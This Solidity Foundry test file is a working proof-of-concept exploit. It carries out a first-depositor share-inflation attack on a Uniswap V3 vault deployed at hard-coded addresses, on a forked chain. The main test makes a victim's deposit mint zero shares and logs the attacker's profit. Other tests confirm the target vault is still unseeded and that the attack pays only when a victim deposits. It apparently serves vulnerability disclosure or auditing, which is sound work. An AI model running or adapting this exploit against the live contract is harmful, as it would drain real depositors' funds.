// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;
import {Test, console2} from "forge-std/Test.sol";

interface IERC20L {
    function balanceOf(address) external view returns (uint256);
    function approve(address,uint256) external returns (bool);
}
interface IUniV3VaultL {
    function deposit(uint256,uint256,int24,int24) external;
    function withdraw(uint256) external;
    function totalShares() external view returns (uint256);
    function userShares(address) external view returns (uint256);
    function tokenId() external view returns (uint256);
    function token0() external view returns (address);
    function token1() external view returns (address);
    function totalLiquidity() external view returns (uint128);
    function pendingFees() external view returns (uint128,uint128);
    function compound() external;
    function rescueTokens(address,uint256) external;
}
interface INfpmL {
    struct IncreaseLiquidityParams { uint256 tokenId; uint256 amount0Desired; uint256 amount1Desired; uint256 amount0Min; uint256 amount1Min; uint256 deadline; }
    struct CollectParams { uint256 tokenId; address recipient; uint128 amount0Max; uint128 amount1Max; }
    function increaseLiquidity(IncreaseLiquidityParams calldata) external payable returns (uint128,uint256,uint256);
    function collect(CollectParams calldata) external payable returns (uint256,uint256);
}
contract FirstDepositorTest is Test {
    IUniV3VaultL constant VAULT = IUniV3VaultL(0xa1bCA9F6d9618348e7C33284082e2959a3449aA8);
    IUniV3VaultL constant SEEDED = IUniV3VaultL(0xD248B1e882c4444674D83eF912713113B719f7Ce);
    INfpmL constant NFPM = INfpmL(0x03a520b32C04BF3bEEf7BEb72E919cf822Ed34f1);
    IERC20L constant ITP = IERC20L(0xBA8CD87120aCA631F59231f9fD6c5469BbEE3440);
    IERC20L constant CBEGGS = IERC20L(0xdDbAbe113c376f51E5817242871879353098c296);
    uint256 constant BLOCK = 73543256;
    address attacker = makeAddr("attacker");
    address victim = makeAddr("victim");
    function setUp() public {
        vm.createSelectFork(vm.envString("FORK_URL"), BLOCK);
        deal(address(ITP), attacker, 1_000_000 ether); deal(address(CBEGGS), attacker, 1_000_000 ether);
        deal(address(ITP), victim, 1_000_000 ether); deal(address(CBEGGS), victim, 1_000_000 ether);
        vm.startPrank(attacker);
        ITP.approve(address(VAULT), type(uint256).max); CBEGGS.approve(address(VAULT), type(uint256).max);
        ITP.approve(address(NFPM), type(uint256).max); CBEGGS.approve(address(NFPM), type(uint256).max);
        vm.stopPrank();
        vm.startPrank(victim);
        ITP.approve(address(VAULT), type(uint256).max); CBEGGS.approve(address(VAULT), type(uint256).max);
        vm.stopPrank();
    }
    function test_positiveControl_liveVictimSharesZero() public {
        (uint128 owe0, uint128 owe1) = VAULT.pendingFees();
        uint256 a0 = ITP.balanceOf(attacker); uint256 a1 = CBEGGS.balanceOf(attacker);
        vm.startPrank(attacker);
        VAULT.deposit(200, 1, -887200, 887200);
        uint256 sharesAttacker = VAULT.userShares(attacker);
        NFPM.increaseLiquidity(INfpmL.IncreaseLiquidityParams({tokenId: VAULT.tokenId(), amount0Desired: 50 ether, amount1Desired: 1 ether, amount0Min: 0, amount1Min: 0, deadline: block.timestamp + 600}));
        vm.stopPrank();
        vm.prank(victim);
        VAULT.deposit(10 ether, 10 ether, -887200, 887200);
        assertEq(VAULT.userShares(victim), 0, "victim shares zero");
        vm.prank(attacker);
        VAULT.withdraw(sharesAttacker);
        console2.log("victim shares", VAULT.userShares(victim));
        console2.log("attacker ITP pnl", int256(ITP.balanceOf(attacker)) - int256(a0));
        console2.log("attacker cbEGGS pnl", int256(CBEGGS.balanceOf(attacker)) - int256(a1));
        (uint128 owe0b, uint128 owe1b) = VAULT.pendingFees();
        assertEq(uint256(owe0b), uint256(owe0), "owed0 unchanged");
        assertEq(uint256(owe1b), uint256(owe1), "owed1 unchanged");
    }
    function test_negativeControl_noVictimNoProfit() public {
        uint256 a0 = ITP.balanceOf(attacker); uint256 a1 = CBEGGS.balanceOf(attacker);
        vm.startPrank(attacker);
        VAULT.deposit(200, 1, -887200, 887200);
        uint256 sa = VAULT.userShares(attacker);
        NFPM.increaseLiquidity(INfpmL.IncreaseLiquidityParams({tokenId: VAULT.tokenId(), amount0Desired: 50 ether, amount1Desired: 1 ether, amount0Min: 0, amount1Min: 0, deadline: block.timestamp + 600}));
        VAULT.withdraw(sa);
        vm.stopPrank();
        console2.log("no-victim ITP pnl", int256(ITP.balanceOf(attacker)) - int256(a0));
        console2.log("no-victim cbEGGS pnl", int256(CBEGGS.balanceOf(attacker)) - int256(a1));
        assertLe(ITP.balanceOf(attacker), a0, "no ITP profit without victim");
        assertLe(CBEGGS.balanceOf(attacker), a1, "no cbEGGS profit without victim");
    }
    function test_negativeControl_guardsRevert() public {
        vm.startPrank(attacker);
        vm.expectRevert(bytes("Not authorized"));
        VAULT.compound();
        vm.expectRevert(bytes("Not owner"));
        VAULT.rescueTokens(address(ITP), 1);
        uint256 tid = VAULT.tokenId();
        vm.expectRevert();
        NFPM.collect(INfpmL.CollectParams({tokenId: tid, recipient: attacker, amount0Max: type(uint128).max, amount1Max: type(uint128).max}));
        vm.stopPrank();
    }
    function test_liveState_unseededAndSeeded() public view {
        assertEq(VAULT.totalShares(), 0, "target unseeded");
        assertEq(uint256(VAULT.totalLiquidity()), 0, "target zero liq");
        assertGt(SEEDED.totalShares(), 0, "seeded vault has shares");
    }
}
